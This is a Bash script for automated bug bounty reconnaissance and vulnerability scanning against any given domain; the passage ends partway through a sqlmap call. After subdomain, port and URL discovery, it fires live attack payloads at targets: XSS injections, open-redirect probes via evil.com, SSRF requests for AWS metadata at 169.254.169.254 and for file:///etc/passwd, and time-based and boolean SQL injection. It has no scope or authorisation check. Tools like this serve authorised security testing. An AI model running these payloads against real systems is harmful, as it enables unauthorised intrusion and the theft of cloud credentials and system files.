#!/bin/bash

# ╔══════════════════════════════════════════════════════════════════╗
# ║          Bug Bounty Recon Automation Script v2.0                 ║
# ║          Advanced Reconnaissance & Vulnerability Scanner          ║
# ╚══════════════════════════════════════════════════════════════════╝
# 
# Usage: ./bug-bounty-recon.sh <domain> [options]
# Options:
#   --quick         : Quick scan (subdomain + http probe only)
#   --full          : Full scan with all modules (default)
#   --skip-install  : Skip tool installation check
#   --threads N     : Number of threads (default: 100)
#   --output DIR    : Custom output directory

set -e

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
MAGENTA='\033[0;35m'
CYAN='\033[0;36m'
WHITE='\033[1;37m'
NC='\033[0m'

# Advanced Configuration
SHODAN_API_KEY="${SHODAN_API_KEY:-}"
GITHUB_TOKEN="${GITHUB_TOKEN:-}"
TELEGRAM_BOT_TOKEN="${TELEGRAM_BOT_TOKEN:-}"
TELEGRAM_CHAT_ID="${TELEGRAM_CHAT_ID:-}"
INTERACTSH_URL="${INTERACTSH_URL:-}"

# Adaptive Rate Limiting
CURRENT_RATE=$THREADS
MIN_RATE=10
MAX_RATE=$THREADS

# Confidence Scoring System
declare -A FINDING_SCORES

# Banner
print_banner() {
    echo -e "${CYAN}"
    cat << "EOF"
    ╔═══════════════════════════════════════════════════════════╗
    ║                                                           ║
    ║     ██████╗ ██╗   ██╗ ██████╗     ██████╗  ██████╗      ║
    ║     ██╔══██╗██║   ██║██╔════╝     ██╔══██╗██╔═══██╗     ║
    ║     ██████╔╝██║   ██║██║  ███╗    ██████╔╝██║   ██║     ║
    ║     ██╔══██╗██║   ██║██║   ██║    ██╔══██╗██║   ██║     ║
    ║     ██████╔╝╚██████╔╝╚██████╔╝    ██████╔╝╚██████╔╝     ║
    ║     ╚═════╝  ╚═════╝  ╚═════╝     ╚═════╝  ╚═════╝      ║
    ║                                                           ║
    ║          Advanced Recon & Vulnerability Scanner          ║
    ║                      Version 2.0                          ║
    ╚═══════════════════════════════════════════════════════════╝
EOF
    echo -e "${NC}"
}

print_status() {
    echo -e "${GREEN}[✓]${NC} $1"
}

print_error() {
    echo -e "${RED}[✗]${NC} $1"
}

print_warning() {
    echo -e "${YELLOW}[!]${NC} $1"
}

print_info() {
    echo -e "${BLUE}[ℹ]${NC} $1"
}

print_progress() {
    echo -e "${MAGENTA}[⚡]${NC} $1"
}

# Telegram notification function
send_telegram() {
    local message="$1"
    if [ -n "$TELEGRAM_BOT_TOKEN" ] && [ -n "$TELEGRAM_CHAT_ID" ]; then
        curl -s -X POST "https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage" \
            -d "chat_id=${TELEGRAM_CHAT_ID}" \
            -d "text=🎯 *BugBounty Alert*%0A${DOMAIN}%0A${message}" \
            -d "parse_mode=Markdown" >/dev/null 2>&1
    fi
}

# Confidence scoring system
score_finding() {
    local vuln_type="$1"
    local url="$2"
    local score="$3"
    local reason="$4"
    
    local key="${vuln_type}::${url}"
    local current="${FINDING_SCORES[$key]:-0}"
    FINDING_SCORES[$key]=$((current + score))
    
    echo "[SCORE+${score}] ${vuln_type} @ ${url} — ${reason}" >> scoring_log.txt
}

# Adaptive curl with rate limiting
adaptive_curl() {
    local url="$1"
    shift
    local max_retries=3
    local retry=0
    
    while [ $retry -lt $max_retries ]; do
        response_code=$(curl -s -o /tmp/curl_response_$$ \
            -w "%{http_code}" \
            "$@" "$url" -m 15 2>/dev/null)
        
        case "$response_code" in
            429|503)
                CURRENT_RATE=$((CURRENT_RATE / 2))
                [ $CURRENT_RATE -lt $MIN_RATE ] && CURRENT_RATE=$MIN_RATE
                print_warning "Rate limited! Slowing down. Waiting 30s..."
                sleep 30
                ((retry++))
                ;;
            200|201|301|302|403|404)
                [ $CURRENT_RATE -lt $MAX_RATE ] && CURRENT_RATE=$((CURRENT_RATE + 5))
                cat /tmp/curl_response_$$
                rm -f /tmp/curl_response_$$
                return 0
                ;;
            *)
                ((retry++))
                sleep 2
                ;;
        esac
    done
    rm -f /tmp/curl_response_$$
    return 1
}

# Parse arguments
SCAN_MODE="full"
SKIP_INSTALL=false
THREADS=100
CUSTOM_OUTPUT=""

parse_args() {
    while [[ $# -gt 0 ]]; do
        case $1 in
            --quick)
                SCAN_MODE="quick"
                shift
                ;;
            --full)
                SCAN_MODE="full"
                shift
                ;;
            --skip-install)
                SKIP_INSTALL=true
                shift
                ;;
            --threads)
                THREADS="$2"
                shift 2
                ;;
            --output)
                CUSTOM_OUTPUT="$2"
                shift 2
                ;;
            -h|--help)
                show_help
                exit 0
                ;;
            *)
                if [ -z "$DOMAIN" ]; then
                    DOMAIN="$1"
                fi
                shift
                ;;
        esac
    done
}

show_help() {
    cat << EOF
Usage: $0 <domain> [options]

Options:
  --quick           Quick scan (subdomain + http probe only)
  --full            Full scan with all modules (default)
  --skip-install    Skip tool installation check
  --threads N       Number of threads (default: 100)
  --output DIR      Custom output directory
  -h, --help        Show this help message

Examples:
  $0 example.com
  $0 example.com --quick
  $0 example.com --threads 200 --output my_recon
EOF
}

# Check if domain is provided
parse_args "$@"

if [ -z "$DOMAIN" ]; then
    print_banner
    print_error "No domain specified!"
    echo ""
    show_help
    exit 1
fi

# Setup output directory
if [ -n "$CUSTOM_OUTPUT" ]; then
    OUTPUT_DIR="$CUSTOM_OUTPUT"
else
    OUTPUT_DIR="recon_${DOMAIN}_$(date +%Y%m%d_%H%M%S)"
fi

mkdir -p "$OUTPUT_DIR"
cd "$OUTPUT_DIR"

print_banner
print_info "Target Domain: ${WHITE}$DOMAIN${NC}"
print_info "Scan Mode: ${WHITE}$SCAN_MODE${NC}"
print_info "Threads: ${WHITE}$THREADS${NC}"
print_info "Output Directory: ${WHITE}$OUTPUT_DIR${NC}"
echo ""

# Function to check if a command exists
command_exists() {
    command -v "$1" >/dev/null 2>&1
}

# Progress bar function
show_progress() {
    local current=$1
    local total=$2
    local width=50
    local percentage=$((current * 100 / total))
    local completed=$((width * current / total))
    local remaining=$((width - completed))
    
    printf "\r${CYAN}Progress: [${NC}"
    printf "%${completed}s" | tr ' ' '█'
    printf "%${remaining}s" | tr ' ' '░'
    printf "${CYAN}] ${WHITE}%3d%%${NC}" $percentage
}

# Function to install Go tools with progress
install_go_tool() {
    local tool=$1
    local repo=$2
    if ! command_exists "$tool"; then
        print_progress "Installing $tool..."
        go install "$repo@latest" 2>/dev/null || print_error "Failed to install $tool"
    else
        print_status "$tool already installed ✓"
    fi
}

# Install prerequisites
install_prerequisites() {
    if [ "$SKIP_INSTALL" = true ]; then
        print_warning "Skipping tool installation check..."
        return
    fi
    
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║           Installing Prerequisites & Tools             ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    # Check Go
    if ! command_exists go; then
        print_error "Go is not installed!"
        print_info "Install Go from: https://golang.org/dl/"
        exit 1
    else
        GO_VERSION=$(go version | awk '{print $3}')
        print_status "Go detected: $GO_VERSION"
    fi
    
    echo ""
    print_info "Installing reconnaissance tools..."
    
    # Install Go-based tools
    local tools=(
        "subfinder:github.com/projectdiscovery/subfinder/v2/cmd/subfinder"
        "shuffledns:github.com/projectdiscovery/shuffledns/cmd/shuffledns"
        "dnsx:github.com/projectdiscovery/dnsx/cmd/dnsx"
        "puredns:github.com/d3mondev/puredns/v2"
        "naabu:github.com/projectdiscovery/naabu/v2/cmd/naabu"
        "httpx:github.com/projectdiscovery/httpx/cmd/httpx"
        "katana:github.com/projectdiscovery/katana/cmd/katana"
        "nuclei:github.com/projectdiscovery/nuclei/v3/cmd/nuclei"
        "gau:github.com/lc/gau/v2/cmd/gau"
        "waybackurls:github.com/tomnomnom/waybackurls"
        "anew:github.com/tomnomnom/anew"
        "qsreplace:github.com/tomnomnom/qsreplace"
        "dalfox:github.com/hahwul/dalfox/v2"
        "uro:github.com/s0md3v/uro"
        "hakrawler:github.com/hakluke/hakrawler"
        "gf:github.com/tomnomnom/gf"
        "unfurl:github.com/tomnomnom/unfurl"
        "dnsgen:github.com/ProjectAnte/dnsgen"
        "alterx:github.com/projectdiscovery/alterx/cmd/alterx"
        "interactsh-client:github.com/projectdiscovery/interactsh/cmd/interactsh-client"
        "subjack:github.com/haccer/subjack"
        "gowitness:github.com/sensepost/gowitness"
        "ffuf:github.com/ffuf/ffuf/v2"
    )
    
    local total=${#tools[@]}
    local current=0
    
    for tool_info in "${tools[@]}"; do
        IFS=':' read -r tool repo <<< "$tool_info"
        install_go_tool "$tool" "$repo"
        ((current++))
        show_progress $current $total
    done
    echo ""
    echo ""
    
    # Download wordlists
    print_info "Downloading wordlists and resources..."
    
    if [ ! -f "../resolvers.txt" ]; then
        print_progress "Downloading DNS resolvers..."
        curl -s https://raw.githubusercontent.com/trickest/resolvers/main/resolvers.txt -o ../resolvers.txt
        print_status "DNS resolvers downloaded"
    fi
    
    if [ ! -f "../n0kovo_subdomains_huge.txt" ]; then
        print_progress "Downloading subdomain wordlist (this may take a while)..."
        curl -s https://raw.githubusercontent.com/n0kovo/n0kovo_subdomains/main/n0kovo_subdomains_huge.txt -o ../n0kovo_subdomains_huge.txt
        print_status "Subdomain wordlist downloaded"
    fi
    
    # Update nuclei templates
    if command_exists nuclei; then
        print_progress "Updating nuclei templates..."
        nuclei -update-templates -silent 2>/dev/null || true
        print_status "Nuclei templates updated"
    fi
    
    echo ""
    print_status "All prerequisites installed successfully! ✓"
    echo ""
}

# Subdomain Enumeration
subdomain_enum() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║              Subdomain Enumeration Phase               ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    # Subfinder
    print_progress "Running subfinder (passive enumeration)..."
    subfinder -d "$DOMAIN" -all -silent -o subfinder_subs.txt 2>/dev/null
    cat subfinder_subs.txt 2>/dev/null | anew subs.txt >/dev/null
    print_status "Subfinder: $(wc -l < subfinder_subs.txt 2>/dev/null || echo 0) subdomains"
    
    # ShuffleDNS
    if [ -f "../n0kovo_subdomains_huge.txt" ] && [ -f "../resolvers.txt" ]; then
        print_progress "Running shuffledns (bruteforce enumeration)..."
        shuffledns -d "$DOMAIN" -r ../resolvers.txt -w ../n0kovo_subdomains_huge.txt -silent -o shuffledns_subs.txt 2>/dev/null
        cat shuffledns_subs.txt 2>/dev/null | anew subs.txt >/dev/null
        print_status "ShuffleDNS: $(wc -l < shuffledns_subs.txt 2>/dev/null || echo 0) subdomains"
    fi
    
    # CRT.sh
    print_progress "Querying crt.sh (certificate transparency)..."
    curl -s "https://crt.sh/?q=%25.$DOMAIN&output=json" 2>/dev/null | jq -r '.[].name_value' 2>/dev/null | sed 's/\*\.//g' | sort -u | anew subs.txt >/dev/null
    
    # Wayback Machine
    print_progress "Querying Wayback Machine..."
    curl -s "http://web.archive.org/cdx/search/cdx?url=*.$DOMAIN/*&output=text&fl=original&collapse=urlkey" 2>/dev/null | sed -e 's_https*://__' -e "s/\/.*//" | sort -u | anew subs.txt >/dev/null
    
    # HackerTarget
    print_progress "Querying HackerTarget API..."
    curl -s "https://api.hackertarget.com/hostsearch/?q=$DOMAIN" 2>/dev/null | grep -oP "^[^,]+" | anew subs.txt >/dev/null
    
    # AlienVault
    print_progress "Querying AlienVault OTX..."
    curl -s "https://otx.alienvault.com/api/v1/indicators/domain/$DOMAIN/url_list?limit=100&page=1" 2>/dev/null | grep -o '"hostname": *"[^"]*' | sed 's/"hostname": "//' | sort -u | anew subs.txt >/dev/null
    
    # URLScan.io
    print_progress "Querying URLScan.io..."
    curl -s "https://urlscan.io/api/v1/search/?q=domain:$DOMAIN" 2>/dev/null | jq -r '.results[].page.domain' 2>/dev/null | sort -u | anew subs.txt >/dev/null
    
    # Juicy subdomains filter
    print_progress "Filtering juicy subdomains..."
    cat subs.txt | grep -E 'api|dev|stg|test|admin|demo|stage|pre|vpn|uat|prod|internal|portal|dashboard|console' | anew juicy_subs.txt >/dev/null
    
    local total_subs=$(wc -l < subs.txt 2>/dev/null || echo 0)
    local juicy_count=$(wc -l < juicy_subs.txt 2>/dev/null || echo 0)
    
    echo ""
    print_status "Total unique subdomains found: ${WHITE}$total_subs${NC}"
    print_status "Juicy subdomains found: ${WHITE}$juicy_count${NC}"
    echo ""
}

# DNS Resolution
dns_resolution() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║                 DNS Resolution Phase                   ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Resolving subdomains with dnsx..."
    if [ -f "../resolvers.txt" ]; then
        dnsx -l subs.txt -r ../resolvers.txt -silent -o resolved.txt 2>/dev/null
    else
        dnsx -l subs.txt -silent -o resolved.txt 2>/dev/null
    fi
    
    local resolved_count=$(wc -l < resolved.txt 2>/dev/null || echo 0)
    print_status "Resolved subdomains: ${WHITE}$resolved_count${NC}"
    echo ""
}

# Port Scanning
port_scan() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║                  Port Scanning Phase                   ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Scanning ports with naabu (top 1000 ports)..."
    naabu -l resolved.txt -rate 5000 -silent -o ports.txt 2>/dev/null
    
    local ports_count=$(wc -l < ports.txt 2>/dev/null || echo 0)
    print_status "Open ports found: ${WHITE}$ports_count${NC}"
    echo ""
}

# HTTP Probing
http_probe() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║                 HTTP Probing Phase                     ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Probing HTTP services with httpx..."
    httpx -l ports.txt -silent -threads "$THREADS" -title -tech-detect -status-code -o alive.txt 2>/dev/null
    
    local alive_count=$(wc -l < alive.txt 2>/dev/null || echo 0)
    print_status "Alive HTTP services: ${WHITE}$alive_count${NC}"
    
    # Extract only URLs for further processing
    cat alive.txt | awk '{print $1}' | anew alive_urls.txt >/dev/null
    echo ""
}

# URL Crawling
url_crawl() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║                  URL Crawling Phase                    ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    # Katana
    print_progress "Running katana crawler..."
    katana -list alive_urls.txt -silent -nc -jc -kf all -fx -xhr -ef woff,css,png,svg,jpg,woff2,jpeg,gif,svg -aff -o katana_urls.txt 2>/dev/null
    cat katana_urls.txt 2>/dev/null | anew urls.txt >/dev/null
    
    # GAU
    print_progress "Running gau (Get All URLs)..."
    cat alive_urls.txt | gau --subs --threads "$THREADS" --o gau_urls.txt 2>/dev/null
    cat gau_urls.txt 2>/dev/null | anew urls.txt >/dev/null
    
    # Waybackurls
    print_progress "Running waybackurls..."
    cat alive_urls.txt | waybackurls 2>/dev/null | anew urls.txt >/dev/null
    
    # Hakrawler
    print_progress "Running hakrawler..."
    cat alive_urls.txt | hakrawler -d 3 -t "$THREADS" 2>/dev/null | anew urls.txt >/dev/null
    
    local total_urls=$(wc -l < urls.txt 2>/dev/null || echo 0)
    print_status "Total unique URLs collected: ${WHITE}$total_urls${NC}"
    echo ""
}

# Extract JS Files
extract_js() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║              JavaScript Files Extraction               ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Extracting JavaScript files..."
    cat urls.txt | grep -i -E "\.js($|\?)" | egrep -v "\.json|\.jsp" | anew js.txt >/dev/null
    
    # Extract endpoints from JS files
    print_progress "Extracting endpoints from JS files..."
    cat js.txt 2>/dev/null | while read url; do
        curl -s "$url" 2>/dev/null | grep -Eo "(http|https)://[a-zA-Z0-9./?=_-]*" | anew js_endpoints.txt >/dev/null
    done
    
    local js_count=$(wc -l < js.txt 2>/dev/null || echo 0)
    local endpoints_count=$(wc -l < js_endpoints.txt 2>/dev/null || echo 0)
    
    print_status "JavaScript files found: ${WHITE}$js_count${NC}"
    print_status "Endpoints extracted from JS: ${WHITE}$endpoints_count${NC}"
    echo ""
}

# Vulnerability Scanning
vuln_scan() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║         Advanced Nuclei Vulnerability Scanning          ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Running nuclei with advanced templates..."
    nuclei -l urls.txt \
        -es info,unknown \
        -ept ssl \
        -ss template-spray \
        -severity critical,high,medium \
        -tags cve,oast,rce,sqli,xss,ssrf,lfi,rce \
        -rate-limit 150 \
        -bulk-size 50 \
        -c 50 \
        -silent \
        -json \
        -o nuclei_results.json \
        2>/dev/null
    
    # Parse JSON results
    print_progress "Parsing and categorizing nuclei results..."
    if [ -f "nuclei_results.json" ]; then
        # Extract by severity
        cat nuclei_results.json | jq -r 'select(.info.severity=="critical") | .matched' 2>/dev/null | anew nuclei_critical.txt >/dev/null || true
        cat nuclei_results.json | jq -r 'select(.info.severity=="high") | .matched' 2>/dev/null | anew nuclei_high.txt >/dev/null || true
        cat nuclei_results.json | jq -r 'select(.info.severity=="medium") | .matched' 2>/dev/null | anew nuclei_medium.txt >/dev/null || true
        cat nuclei_results.json | jq -r 'select(.info.severity=="low") | .matched' 2>/dev/null | anew nuclei_low.txt >/dev/null || true
        
        # Extract by vulnerability type
        cat nuclei_results.json | jq -r 'select(.info.tags[] | contains("xss")) | .matched' 2>/dev/null | anew nuclei_xss.txt >/dev/null || true
        cat nuclei_results.json | jq -r 'select(.info.tags[] | contains("sqli")) | .matched' 2>/dev/null | anew nuclei_sqli.txt >/dev/null || true
        cat nuclei_results.json | jq -r 'select(.info.tags[] | contains("ssrf")) | .matched' 2>/dev/null | anew nuclei_ssrf.txt >/dev/null || true
        cat nuclei_results.json | jq -r 'select(.info.tags[] | contains("rce")) | .matched' 2>/dev/null | anew nuclei_rce.txt >/dev/null || true
        cat nuclei_results.json | jq -r 'select(.info.tags[] | contains("lfi")) | .matched' 2>/dev/null | anew nuclei_lfi.txt >/dev/null || true
        
        # Create detailed report
        cat nuclei_results.json | jq -r '.matched + " [" + .info.severity + "] " + .info.name' 2>/dev/null > nuclei.txt || true
    fi
    
    local total=$(wc -l < nuclei.txt 2>/dev/null || echo 0)
    local critical=$(wc -l < nuclei_critical.txt 2>/dev/null || echo 0)
    local high=$(wc -l < nuclei_high.txt 2>/dev/null || echo 0)
    local medium=$(wc -l < nuclei_medium.txt 2>/dev/null || echo 0)
    local low=$(wc -l < nuclei_low.txt 2>/dev/null || echo 0)
    
    echo ""
    print_status "Total nuclei findings: ${WHITE}$total${NC}"
    [ $critical -gt 0 ] && echo -e "  ${RED}├─ Critical: $critical${NC}"
    [ $high -gt 0 ] && echo -e "  ${RED}├─ High: $high${NC}"
    [ $medium -gt 0 ] && echo -e "  ${YELLOW}├─ Medium: $medium${NC}"
    [ $low -gt 0 ] && echo -e "  ${GREEN}└─ Low: $low${NC}"
    echo ""
}

# XSS Detection - Advanced with verification
xss_detection() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║         Advanced XSS Vulnerability Detection           ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Filtering URLs with parameters..."
    cat urls.txt | grep "=" | uro | anew params_urls.txt >/dev/null
    
    print_progress "Filtering HTML/XML content-type URLs for XSS..."
    cat params_urls.txt | httpx -silent -mc 200 -ct -threads "$THREADS" 2>/dev/null | grep -iE "text/html|application/xhtml\+xml|application/xml|text/xml|image/svg\+xml" | cut -d '[' -f1 | anew xss_targets.txt >/dev/null
    
    print_progress "Testing for reflected XSS with dalfox (deep scan)..."
    dalfox file xss_targets.txt \
        --deep-domxss \
        --mining-dict \
        --mining-dom \
        --skip-bav \
        --only-poc \
        --format json \
        -o xss_results.json \
        --silence 2>/dev/null || true
    
    # Parse and verify XSS results
    print_progress "Verifying XSS findings..."
    if [ -f "xss_results.json" ]; then
        cat xss_results.json | jq -r '.data[] | select(.type=="POC") | .poc_url' 2>/dev/null | anew xss_verified.txt >/dev/null || true
        
        # Test reflection manually for high confidence
        cat xss_targets.txt | while read url; do
            test_url=$(echo "$url" | qsreplace "xss9z8y7x6w5v")
            response=$(curl -s -L "$test_url" 2>/dev/null)
            if echo "$response" | grep -q "xss9z8y7x6w5v"; then
                echo "$url" | anew xss_reflected.txt >/dev/null
            fi
        done
    fi
    
    # Advanced payload testing
    print_progress "Testing advanced XSS payloads..."
    cat xss_reflected.txt 2>/dev/null | while read url; do
        # Test multiple contexts
        for payload in '"><svg/onload=alert(1)>' '<img src=x onerror=alert(1)>' 'javascript:alert(1)' '${alert(1)}' '<iframe src=javascript:alert(1)>'; do
            test_url=$(echo "$url" | qsreplace "$payload")
            response=$(curl -s -L "$test_url" -H "User-Agent: Mozilla/5.0" 2>/dev/null)
            if echo "$response" | grep -qF "$payload"; then
                echo "$test_url" | anew xss_confirmed.txt >/dev/null
                break
            fi
        done
    done
    
    local params_count=$(wc -l < params_urls.txt 2>/dev/null || echo 0)
    local targets_count=$(wc -l < xss_targets.txt 2>/dev/null || echo 0)
    local reflected_count=$(wc -l < xss_reflected.txt 2>/dev/null || echo 0)
    local confirmed_count=$(wc -l < xss_confirmed.txt 2>/dev/null || echo 0)
    
    print_status "URLs with parameters: ${WHITE}$params_count${NC}"
    print_status "Valid XSS targets (HTML content): ${WHITE}$targets_count${NC}"
    print_status "Reflected parameters: ${WHITE}$reflected_count${NC}"
    print_status "Confirmed XSS vulnerabilities: ${WHITE}${RED}$confirmed_count${NC}"
    echo ""
}

# Open Redirect Detection - Advanced with verification
open_redirect() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║      Advanced Open Redirect Vulnerability Detection    ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Identifying redirect parameters..."
    cat urls.txt | grep -iE "(url=|redirect=|next=|return=|redir=|dest=|destination=|rurl=|redirect_uri=|continue=|view=|target=|to=|out=|link=)" | anew redirect_params.txt >/dev/null
    
    print_progress "Testing for open redirects with verification..."
    cat redirect_params.txt | while read url; do
        # Test with evil.com
        test_url=$(echo "$url" | qsreplace "https://evil.com")
        response=$(curl -s -I -L "$test_url" -w "%{url_effective}" -o /dev/null 2>/dev/null)
        
        if echo "$response" | grep -q "evil.com"; then
            echo "$url" | anew openredirect_confirmed.txt >/dev/null
            echo "[CONFIRMED] $url" >> openredirect_details.txt
        fi
        
        # Test with protocol bypass
        test_url2=$(echo "$url" | qsreplace "//evil.com")
        response2=$(curl -s -I -L "$test_url2" -w "%{url_effective}" -o /dev/null 2>/dev/null)
        
        if echo "$response2" | grep -q "evil.com"; then
            echo "$url" | anew openredirect_confirmed.txt >/dev/null
            echo "[CONFIRMED-PROTOCOL-BYPASS] $url" >> openredirect_details.txt
        fi
    done
    
    # Test with httpx for faster verification
    print_progress "Running httpx verification..."
    cat redirect_params.txt | qsreplace "https://evil.com" | httpx -silent -follow-redirects -status-code -location -threads "$THREADS" 2>/dev/null | grep "evil.com" | cut -d ' ' -f1 | anew openredirect_httpx.txt >/dev/null
    
    local params_count=$(wc -l < redirect_params.txt 2>/dev/null || echo 0)
    local confirmed_count=$(wc -l < openredirect_confirmed.txt 2>/dev/null || echo 0)
    
    print_status "Redirect parameters found: ${WHITE}$params_count${NC}"
    print_status "Confirmed open redirects: ${WHITE}${RED}$confirmed_count${NC}"
    echo ""
}

# SSRF Detection - Advanced with verification
ssrf_detection() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║          Advanced SSRF Vulnerability Detection         ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Identifying SSRF-prone parameters..."
    cat urls.txt | grep -iE "(url=|uri=|path=|dest=|redirect=|file=|load=|read=|src=|source=|target=|view=|data=)" | anew ssrf_params.txt >/dev/null
    
    # Generate unique identifier for this scan
    SSRF_ID="ssrf_$(date +%s)_$(shuf -i 1000-9999 -n 1)"
    
    print_warning "For SSRF testing, use Burp Collaborator or interact.sh"
    print_info "Example: interactsh-client or use https://interact.sh"
    
    print_progress "Testing for SSRF with localhost/internal IPs..."
    cat ssrf_params.txt | while read url; do
        # Test localhost
        test_url=$(echo "$url" | qsreplace "http://127.0.0.1")
        response=$(curl -s -L "$test_url" -m 5 2>/dev/null)
        response_code=$(curl -s -o /dev/null -w "%{http_code}" -L "$test_url" -m 5 2>/dev/null)
        
        if [ "$response_code" = "200" ] && [ -n "$response" ]; then
            echo "$url" | anew ssrf_localhost.txt >/dev/null
            echo "[LOCALHOST-SSRF] $url -> Response: $response_code" >> ssrf_details.txt
        fi
        
        # Test internal IP
        test_url2=$(echo "$url" | qsreplace "http://169.254.169.254/latest/meta-data/")
        response2=$(curl -s -L "$test_url2" -m 5 2>/dev/null)
        
        if echo "$response2" | grep -qE "(ami-id|instance-id|hostname)"; then
            echo "$url" | anew ssrf_metadata.txt >/dev/null
            echo "[AWS-METADATA-SSRF] $url" >> ssrf_details.txt
        fi
        
        # Test file protocol
        test_url3=$(echo "$url" | qsreplace "file:///etc/passwd")
        response3=$(curl -s -L "$test_url3" -m 5 2>/dev/null)
        
        if echo "$response3" | grep -q "root:"; then
            echo "$url" | anew ssrf_file_protocol.txt >/dev/null
            echo "[FILE-PROTOCOL-SSRF] $url" >> ssrf_details.txt
        fi
    done
    
    # Test with different protocols
    print_progress "Testing various SSRF protocols..."
    cat ssrf_params.txt | head -20 | while read url; do
        for protocol in "gopher://" "dict://" "ftp://" "tftp://"; do
            test_url=$(echo "$url" | qsreplace "${protocol}127.0.0.1")
            response=$(curl -s -L "$test_url" -m 3 2>/dev/null)
            if [ -n "$response" ]; then
                echo "$url -> $protocol" | anew ssrf_protocols.txt >/dev/null
            fi
        done
    done
    
    local params_count=$(wc -l < ssrf_params.txt 2>/dev/null || echo 0)
    local localhost_count=$(wc -l < ssrf_localhost.txt 2>/dev/null || echo 0)
    local metadata_count=$(wc -l < ssrf_metadata.txt 2>/dev/null || echo 0)
    local file_count=$(wc -l < ssrf_file_protocol.txt 2>/dev/null || echo 0)
    
    print_status "SSRF-prone parameters: ${WHITE}$params_count${NC}"
    print_status "Localhost SSRF: ${WHITE}${RED}$localhost_count${NC}"
    print_status "Metadata SSRF: ${WHITE}${RED}$metadata_count${NC}"
    print_status "File protocol SSRF: ${WHITE}${RED}$file_count${NC}"
    echo ""
}

# SQLi Detection - Advanced with verification
sqli_detection() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║         Advanced SQLi Vulnerability Detection          ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Identifying potential SQLi parameters..."
    cat urls.txt | grep -iE "(id=|pid=|category=|cat=|action=|sid=|dir=|search=|item=|page=|user=|account=|product=)" | anew sqli_params.txt >/dev/null
    
    print_progress "Testing for SQL error messages..."
    cat sqli_params.txt | while read url; do
        # Test with single quote
        test_url=$(echo "$url" | sed "s/=\([^&]*\)/=\1'/")
        response=$(curl -s -L "$test_url" 2>/dev/null)
        
        # Check for SQL error patterns
        if echo "$response" | grep -qiE "(SQL syntax|mysql_fetch|Warning: mysql|MySQLSyntaxErrorException|valid MySQL result|PostgreSQL.*ERROR|Warning: pg_|valid PostgreSQL result|SQLite.*error|SQLITE_ERROR|ORA-[0-9]{5}|Oracle error|SQL Server.*error|Microsoft.*ODBC|ODBC.*Driver|SQLServer JDBC Driver|com.microsoft.sqlserver|Unclosed quotation mark|quoted string not properly terminated)"; then
            echo "$url" | anew sqli_error_based.txt >/dev/null
            echo "[ERROR-BASED] $url" >> sqli_details.txt
        fi
        
        # Test with sleep payload for time-based
        test_url2=$(echo "$url" | sed "s/=\([^&]*\)/=\1' AND SLEEP(5)--/")
        start_time=$(date +%s)
        curl -s -L "$test_url2" -m 10 >/dev/null 2>&1
        end_time=$(date +%s)
        duration=$((end_time - start_time))
        
        if [ $duration -ge 5 ]; then
            echo "$url" | anew sqli_time_based.txt >/dev/null
            echo "[TIME-BASED] $url (Delay: ${duration}s)" >> sqli_details.txt
        fi
    done
    
    # Test with boolean-based payloads
    print_progress "Testing boolean-based SQLi..."
    cat sqli_params.txt | head -50 | while read url; do
        # Get baseline response
        baseline=$(curl -s -L "$url" 2>/dev/null | wc -c)
        
        # Test with true condition
        test_true=$(echo "$url" | sed "s/=\([^&]*\)/=\1' AND '1'='1/")
        response_true=$(curl -s -L "$test_true" 2>/dev/null | wc -c)
        
        # Test with false condition
        test_false=$(echo "$url" | sed "s/=\([^&]*\)/=\1' AND '1'='2/")
        response_false=$(curl -s -L "$test_false" 2>/dev/null | wc -c)
        
        # If true matches baseline but false differs significantly
        if [ $response_true -eq $baseline ] && [ $response_false -lt $((baseline - 100)) ]; then
            echo "$url" | anew sqli_boolean_based.txt >/dev/null
            echo "[BOOLEAN-BASED] $url" >> sqli_details.txt
        fi
    done
    
    # Advanced: Test with sqlmap on confirmed targets
    if command_exists sqlmap && [ -f "sqli_error_based.txt" ]; then
        print_progress "Running sqlmap on error-based SQLi targets..."
        sqlmap -m sqli_error_based.txt \
            --batch \
            --random-agent \
            --level 2 \
